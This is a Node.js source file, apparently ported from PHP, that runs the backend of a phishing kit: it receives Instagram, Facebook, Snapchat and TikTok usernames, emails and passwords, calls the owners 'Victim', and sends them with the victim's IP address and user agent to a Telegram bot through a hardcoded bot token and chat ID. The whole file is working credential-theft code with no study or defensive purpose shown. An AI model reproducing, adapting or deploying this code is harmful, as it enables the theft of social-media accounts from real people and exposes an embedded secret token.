const http = require('http');
const https = require('https');
const url = require('url');

const botToken = "9126912201:AAFX4g0NHoqVDs-xasvy7z5if6V-KWwg8ZM";

const server = http.createServer(async (req, res) => {
    res.setHeader('Content-Type', 'application/json');

    const parsedUrl = url.parse(req.url, true);
    const query = parsedUrl.query;
    const ipAddress = req.socket.remoteAddress;
    const userAgent = req.headers['user-agent'] || '';

    if ((req.method === 'GET' || req.method === 'POST') && query.method) {
        const method = query.method;

        if (method === 'insta' && query.username && query.email && query.pass && query.id) {
            const username = query.username;
            const email = query.email;
            const password = query.pass;
            const chatID = query.id;

            const message = `<b>New Instagram Account Data</b>\n\n<b>🙂 Victim Username :</b> ${username} \n\n<b>🔆 Email/Number :</b> <code>${email}</code> \n<b>📛 Password :</b> <code>${password}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;

            const data = new URLSearchParams({
                chat_id: chatID,
                text: message,
                parse_mode: 'HTML'
            });

            try {
                const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage?${data.toString()}`);
                if (response.ok) {
                    res.end(JSON.stringify({ success: true }));
                } else {
                    res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
                }
            } catch (err) {
                res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
            }

        } else if (method === 'facebook' && query.email && query.password) {
            const email = query.email;
            const password = query.password;
            const chatID = query.id;

            const message = `<b>New Snapchat Account Details</b>\n\n<b>🔆 Email :</b> <code>${email}</code>\n<b>📛 Password :</b> <code>${password}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;

            const data = new URLSearchParams({
                chat_id: chatID,
                text: message,
                parse_mode: 'HTML'
            });

            try {
                const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage?${data.toString()}`);
                if (response.ok) {
                    res.end(JSON.stringify({ success: true }));
                } else {
                    res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
                }
            } catch (err) {
                res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
            }

        } else if (method === 'snapchat' && query.logmail && query.logpass && query.id) {
            const logmail = query.logmail;
            const logpass = query.logpass;
            const chatID = query.id;

            const message = `<b>New Snapchat Account Data</b>\n\n<b>🔆 Email :</b> <code>${logmail}</code>\n<b>📛 Password :</b> <code>${logpass}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;

            const data = new URLSearchParams({
                chat_id: chatID,
                text: message,
                parse_mode: 'HTML'
            });

            try {
                const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage?${data.toString()}`);
                if (response.ok) {
                    res.end(JSON.stringify({ success: true }));
                } else {
                    res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
                }
            } catch (err) {
                res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
            }

        } else if (method === 'Tiktok' && query.email && query.password) {
            // Note: PHP code references undefined variables $logmail and $logpass here; converted to query.email and query.password safely.
            const email = query.email;
            const password = query.password;

            const message = `<b>New TikTok Data</b>\n\n<b>🔆 Email :</b> <code>${email}</code>\n<b>📛 Password :</b> <code>${password}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;

            const data = new URLSearchParams({
                chat_id: "7336312975",
                text: message,
                parse_mode: 'HTML'
            });

            try {
                const response = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage?${data.toString()}`);
                if (response.ok) {
                    res.end(JSON.stringify({ success: true }));
                } else {
                    res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
                }
            } catch (err) {
                res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
            }

        } else {
            res.end(JSON.stringify({ success: false, message: 'Invalid method or missing parameters' }));
        }
    } else {
        res.end(JSON.stringify({ success: false, message: 'Request method not supported or no method specified' }));
    }
});

const PORT = process.global?.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
